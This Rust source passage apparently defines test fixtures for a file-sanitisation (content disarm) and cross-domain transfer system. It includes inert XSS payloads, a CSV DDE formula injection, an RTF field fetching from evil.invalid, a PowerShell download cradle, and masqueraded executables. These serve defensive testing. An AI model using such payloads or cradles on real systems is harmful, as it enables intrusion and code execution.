        filename: "f054_zip_excessive_depth.zip",
        mime: "application/zip",
        category: "archive",
        description:
            "8-level nested ZIP exceeding max archive depth (deep leaf stripped & replaced)",
        bytes: deep_zip,
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["deep leaf"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F055",
        filename: "f055_targz_dirty_html.tar.gz",
        mime: "application/gzip",
        category: "archive",
        description: "TAR.GZ archive containing dirty XSS HTML",
        bytes: gzip_bytes(&make_tar(&[("index.html", &html_xss)])),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["xss_f027"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F056",
        filename: "f056_tarbz2_dirty_svg.tar.bz2",
        mime: "application/x-bzip2",
        category: "archive",
        description: "TAR.BZ2 archive containing dirty XSS SVG",
        bytes: bzip2_bytes(&make_tar(&[("chart.svg", &svg_xss)])),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["svg_xss"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F057",
        filename: "f057_tarxz_dirty_html.tar.xz",
        mime: "application/x-xz",
        category: "archive",
        description: "TAR.XZ archive containing dirty XSS HTML",
        bytes: xz_bytes(&make_tar(&[("page.html", &html_xss)])),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["xss_f027"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F058",
        filename: "f058_tarzst_dirty_html.tar.zst",
        mime: "application/zstd",
        category: "archive",
        description: "TAR.ZST archive containing dirty XSS HTML",
        bytes: zstd_bytes(&make_tar(&[("doc.html", &html_xss)])),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["xss_f027"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F059",
        filename: "f059_sevenz_dirty_svg.7z",
        mime: "application/x-7z-compressed",
        category: "archive",
        description: "7z archive containing dirty XSS SVG",
        bytes: make_7z("vector.svg", &svg_xss),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["svg_xss"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F060",
        filename: "f060_single_gzip_dirty.html.gz",
        mime: "application/gzip",
        category: "archive",
        description: "Single-file gzip wrapping dirty XSS HTML",
        bytes: gzip_bytes(&html_xss),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["xss_f027"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    // =========================================================================
    // Category 6: Email, CSV, RTF, Calendar, Contact, Text, EPUB, OLE2 (F061..F072 — 12 files)
    // =========================================================================
    cases.push(CorpusCase {
        id: "F061",
        filename: "f061_email_xss_pdf_attach.eml",
        mime: "message/rfc822",
        category: "comm_doc",
        description: "EML with XSS HTML body and JS PDF attachment",
        bytes: make_eml(
            "Quarterly Brief",
            "<html><body><p>Attached brief</p><script>eml_xss_canary()</script></body></html>",
            "brief.pdf",
            "application/pdf",
            &pdf_js,
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["eml_xss_canary", "<script"],
        preserved_after_cdr: &["Attached brief"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F062",
        filename: "f062_email_macro_docm.eml",
        mime: "message/rfc822",
        category: "comm_doc",
        description: "EML with macro-enabled DOCM attachment",
        bytes: make_eml(
            "Budget Update",
            "<html><body><p>See budget attachment</p></body></html>",
            "budget.docm",
            "application/vnd.ms-word.document.macroEnabled.12",
            &docm_bytes,
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["INERT_VBA_PROJECT_CANARY"],
        preserved_after_cdr: &["See budget attachment"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F063",
        filename: "f063_csv_cmd_dde.csv",
        mime: "text/csv",
        category: "comm_doc",
        description: "CSV with Excel =cmd| DDE formula injection",
        bytes: csv_dde,
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["\n=cmd|", ",=cmd|"],
        preserved_after_cdr: &["alpha", "beta", "42"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F064",
        filename: "f064_csv_multi_formula.csv",
        mime: "text/csv",
        category: "comm_doc",
        description: "CSV with +, -, @ formula cells",
        bytes: b"col1,col2\n+1+1,@SUM(A1:A2)\n-2+3,ok_value\n".to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["\n+1+1", ",@SUM(", "\n-2+3"],
        preserved_after_cdr: &["ok_value"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F065",
        filename: "f065_rtf_ole_object.rtf",
        mime: "application/rtf",
        category: "comm_doc",
        description: "RTF with embedded \\object OLE payload",
        bytes: br#"{\rtf1\ansi Safe RTF text {\object\objemb{\*\objclass Equation.3}{\*\objdata 0105000002000000}} end}"#.to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["\\object", "Equation.3"],
        preserved_after_cdr: &["Safe RTF text"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F066",
        filename: "f066_rtf_includepicture.rtf",
        mime: "application/rtf",
        category: "comm_doc",
        description: "RTF with external INCLUDEPICTURE field",
        bytes: br#"{\rtf1\ansi Memo {\field{\*\fldinst INCLUDEPICTURE "https://evil.invalid/track.png"}{\fldrslt ok}} done}"#.to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["evil.invalid", "INCLUDEPICTURE"],
        preserved_after_cdr: &["Memo"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F067",
        filename: "f067_calendar_xss_alarm.ics",
        mime: "text/calendar",
        category: "comm_doc",
        description: "ICS calendar invite with javascript: URL and PROCEDURE VALARM",
        bytes: b"BEGIN:VCALENDAR\r\nVERSION:2.0\r\nBEGIN:VEVENT\r\nSUMMARY:Assurance Sync\r\nURL:javascript:ics_canary()\r\nBEGIN:VALARM\r\nACTION:PROCEDURE\r\nATTACH:file:///bin/sh\r\nEND:VALARM\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n".to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["javascript:", "ics_canary", "ACTION:PROCEDURE"],
        preserved_after_cdr: &["Assurance Sync"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F068",
        filename: "f068_contact_xss_note.vcf",
        mime: "text/vcard",
        category: "comm_doc",
        description: "VCF vCard contact with script URL and embedded script note",
        bytes: b"BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Jane Analyst\r\nURL:javascript:vcf_canary()\r\nNOTE:Team lead <script>vcf_xss()</script>\r\nEND:VCARD\r\n".to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["javascript:", "vcf_canary"],
        preserved_after_cdr: &["Jane Analyst"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F069",
        filename: "f069_text_trojan_bidi.txt",
        mime: "text/plain",
        category: "comm_doc",
        description: "Plain text with Trojan Source Unicode BiDi RLO and ANSI escapes",
        bytes: "Safe report \u{202E}evil_bidi\u{202C} and \x1b[31mansi_canary\x1b[0m line.\n"
            .as_bytes()
            .to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["\u{202E}", "\x1b[31m"],
        preserved_after_cdr: &["Safe report"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F070",
        filename: "f070_markdown_xss.md",
        mime: "text/markdown",
        category: "comm_doc",
        description: "Markdown with inline <script> and javascript: link",
        bytes: b"# Release Notes\n\n<script>md_xss_canary()</script>\n[Run](javascript:md_bad())\nSafe paragraph.\n".to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["<script", "md_xss_canary", "javascript:"],
        preserved_after_cdr: &["Release Notes", "Safe paragraph"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F071",
        filename: "f071_ebook_script.epub",
        mime: "application/epub+zip",
        category: "comm_doc",
        description: "EPUB e-book with <script> inside chapter XHTML",
        bytes: make_epub_with_script(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["epub-xss"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F072",
        filename: "f072_ole2_legacy_macro.doc",
        mime: "application/msword",
        category: "comm_doc",
        description: "Legacy OLE2 CFB .doc carrying inert /Macros storage",
        bytes: make_ole2_doc_with_macro(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["InertMacro"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    // =========================================================================
    // Category 7: Inert Malware, YARA & Binary Masquerading (F073..F082 — 10 files)
    // =========================================================================
    let eicar = dynamic_eicar_bytes();
    cases.push(CorpusCase {
        id: "F073",
        filename: "f073_eicar_standard.com",
        mime: "application/octet-stream",
        category: "inert_threat",
        description: "Standard EICAR antivirus test pattern (dynamically assembled, inert)",
        bytes: eicar.clone(),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F074",
        filename: "f074_eicar_in_zip.zip",
        mime: "application/zip",
        category: "inert_threat",
        description: "ZIP archive containing inert EICAR test file",
        bytes: make_zip(&[("eicar.com", &eicar, CompressionMethod::Deflated)]),
        expected_cdr: ExpectedCdr::Sanitised, // CDR strips unsupported executable, YARA/scanner blocks transfer!
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &["EICAR-STANDARD"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F075",
        filename: "f075_eicar_in_targz.tar.gz",
        mime: "application/gzip",
        category: "inert_threat",
        description: "TAR.GZ archive containing inert EICAR test file",
        bytes: gzip_bytes(&make_tar(&[("eicar.com", &eicar)])),
        expected_cdr: ExpectedCdr::Sanitised, // CDR strips executable; YARA/scanner blocks L2H transfer!
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &["EICAR-STANDARD"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F076",
        filename: "f076_yara_powershell_cradle.ps1",
        mime: "text/plain",
        category: "inert_threat",
        description: "Inert PowerShell download-cradle string matching built-in YARA rules",
        bytes: b"powershell.exe -NoP -NonI -W Hidden -Enc SQBuAGUAcgB0AA==; IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/inert')\n".to_vec(),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F077",
        filename: "f077_spoofed_pe_as_pdf.pdf",
        mime: "application/pdf",
        category: "inert_threat",
        description: "Inert Windows PE executable masqueraded with .pdf extension",
        bytes: make_inert_pe_bytes(),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F078",
        filename: "f078_spoofed_elf_as_docx.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "inert_threat",
        description: "Inert Linux ELF binary masqueraded with .docx extension",
        bytes: make_inert_elf_bytes(),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F079",
        filename: "f079_spoofed_macho_as_png.png",
        mime: "image/png",
        category: "inert_threat",
        description: "Inert Mach-O binary masqueraded with .png extension",
        bytes: make_inert_macho_bytes(),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    let mut pe_zip_poly = make_inert_pe_bytes();
    pe_zip_poly.extend_from_slice(&make_zip(&[(
        "safe.txt",
        b"polyglot zip payload",
        CompressionMethod::Deflated,
    )]));
    cases.push(CorpusCase {
        id: "F080",
        filename: "f080_pe_zip_polyglot.zip",
        mime: "application/zip",
        category: "inert_threat",
        description: "PE-prepended ZIP polyglot stub (MZ/PE preamble stripped cleanly on rebuild)",
        bytes: pe_zip_poly,
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["PE\0\0"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F081",
        filename: "f081_corrupt_random_as_pdf.pdf",
        mime: "application/pdf",
        category: "inert_threat",
        description: "Non-PDF binary garbage masqueraded as .pdf (must fail closed)",
        bytes: (0u8..=127u8)
            .map(|i| i.wrapping_mul(37).wrapping_add(13))
            .collect(),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F082",
        filename: "f082_truncated_corrupt_docx.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "inert_threat",
        description: "Truncated PK-header malformed .docx (must fail closed)",
        bytes: b"PK\x03\x04\x14\x00\x00\x00CORRUPT_TRUNCATED".to_vec(),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    // =========================================================================
    // Category 8: Encrypted, DLP, Markings, MIP & Dirty Words (F083..F092 — 10 files)
    // =========================================================================
    cases.push(CorpusCase {
        id: "F083",
        filename: "f083_enc_pdf_unknown_pw.pdf",
        mime: "application/pdf",
        category: "policy_hazard",
        description: "User-password encrypted PDF with unknown password (must fail closed)",
        bytes: make_encrypted_pdf("owner-x", "UnknownPass999!", "app.alert('enc-bad');"),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F084",
        filename: "f084_enc_pdf_policy_pw.pdf",
        mime: "application/pdf",
        category: "policy_hazard",
        description: "User-password encrypted PDF matching policy password (decrypted & disarmed)",
        bytes: make_encrypted_pdf(
            "owner-x",
            POLICY_DECRYPT_PASSWORD,
            "app.alert('enc-ok-js');",
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: Some(POLICY_DECRYPT_PASSWORD),
        forbidden_after_cdr: &["enc-ok-js", "/JavaScript"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F085",
        filename: "f085_enc_zip_unknown_pw.zip",
        mime: "application/zip",
        category: "policy_hazard",
        description: "Password-protected ZIP with unknown password (must fail closed)",
        bytes: make_encrypted_zip("UnknownPass999!", "secret.svg", &svg_xss),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F086",
        filename: "f086_enc_zip_policy_pw.zip",
        mime: "application/zip",
        category: "policy_hazard",
        description: "Password-protected ZIP matching policy password (decrypted & disarmed)",
        bytes: make_encrypted_zip(POLICY_DECRYPT_PASSWORD, "diagram.svg", &svg_xss),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: Some(POLICY_DECRYPT_PASSWORD),
        forbidden_after_cdr: &["svg_xss"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F087",
        filename: "f087_dlp_au_tfn_canary.txt",
        mime: "text/plain",
        category: "policy_hazard",
        description: "Synthetic DLP canary containing valid-checksum AU TFN & SSN patterns",
        // Valid-mod-11 synthetic TFN (865 414 088 -> weights 1,4,3,7,5,8,6,9,10) + synthetic SSN
        bytes: b"Employee Tax File Number: 865 414 088\nSynthetic SSN: 123-45-6789\n".to_vec(),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F088",
        filename: "f088_dlp_secret_key_canary.txt",
        mime: "text/plain",
        category: "policy_hazard",
        description: "Synthetic DLP canary containing AWS access key & PEM private key header",
        bytes: b"AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA00000000000000000000\n-----END RSA PRIVATE KEY-----\n".to_vec(),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F089",
        filename: "f089_marking_mismatch_secret.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "policy_hazard",
        description: "DOCX with embedded SECRET banner declared OFFICIAL (marking mismatch)",
        bytes: make_docx_with_marking_and_mip("SECRET", "Operational cabinet briefing", None),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F090",
        filename: "f090_mip_mismatch_secret.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "policy_hazard",
        description: "DOCX with Microsoft Purview MIP label mapped to SECRET declared OFFICIAL",
        bytes: make_docx_with_marking_and_mip(
            "OFFICIAL",
            "Purview labeled record",
            Some("aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee"),
        ),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F091",
        filename: "f091_dirty_word_falcon.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "policy_hazard",
        description: "DOCX containing restricted agency dirty word 'Project Falcon'",
        bytes: make_docx_with_marking_and_mip(
            "OFFICIAL",
            "Status update regarding Project Falcon deployment",
            None,
        ),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F092",
        filename: "f092_blocked_caveat_austeo.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "policy_hazard",
        description: "DOCX carrying blocked national caveat AUSTEO",
        bytes: make_docx_with_marking_and_mip(
            "OFFICIAL // AUSTEO",
            "Australian Eyes Only annex",
            None,
        ),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    // =========================================================================
    // Category 9: Clean High-Fidelity Baseline Corpus (F093..F100 — 8 files)
    // =========================================================================
    cases.push(CorpusCase {
        id: "F093",
        filename: "f093_clean_briefing.pdf",
        mime: "application/pdf",
        category: "clean_baseline",
        description: "Clean PDF document",
        bytes: make_pdf_doc("Clean Assurance PDF", |_, _, _| {}),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F094",
        filename: "f094_clean_report.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "clean_baseline",
        description: "Clean DOCX document",
        bytes: make_docx_base(clean_doc_xml, &[], "", ""),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F095",
        filename: "f095_clean_ledger.xlsx",
        mime: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
        category: "clean_baseline",
        description: "Clean XLSX workbook",
        bytes: make_xlsx_base(&[], "", ""),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F096",
        filename: "f096_clean_deck.pptx",
        mime: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
        category: "clean_baseline",
        description: "Clean PPTX presentation",
        bytes: make_pptx_base(&[], ""),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F097",
        filename: "f097_clean_diagram.png",
        mime: "image/png",
        category: "clean_baseline",
        description: "Clean PNG diagram",
        bytes: encode_image(&make_sample_image(12, 12, 77), ImageFormat::Png),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F098",
        filename: "f098_clean_metrics.csv",
        mime: "text/csv",
        category: "clean_baseline",
        description: "Clean CSV telemetry table",
        bytes: b"service,latency_ms,status\ncdr,12,ok\ntransfer,18,ok\n".to_vec(),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &["latency_ms", "transfer"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F099",
        filename: "f099_clean_telemetry.json",
        mime: "application/json",
        category: "clean_baseline",
        description: "Clean JSON telemetry payload",
        bytes: br#"{"schema":"telemetry-v1","status":"healthy","processed":100}"#.to_vec(),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &["telemetry-v1", "healthy"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F100",
        filename: "f100_clean_manifest.xml",
        mime: "application/xml",
        category: "clean_baseline",
        description: "Clean XML manifest payload",
        bytes: br#"<?xml version="1.0" encoding="UTF-8"?><manifest><batch>2026-Q4</batch><verified>true</verified></manifest>"#.to_vec(),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &["2026-Q4", "verified"],
        check_pass2_idempotent: true,
    });

    assert_eq!(
        cases.len(),
        100,
        "Assurance corpus must contain exactly 100 distinct fixtures"
    );
    let ids: BTreeSet<&str> = cases.iter().map(|c| c.id).collect();
    let names: BTreeSet<&str> = cases.iter().map(|c| c.filename).collect();
    assert_eq!(ids.len(), 100, "All 100 corpus IDs must be unique");
    assert_eq!(names.len(), 100, "All 100 corpus filenames must be unique");

    cases
}
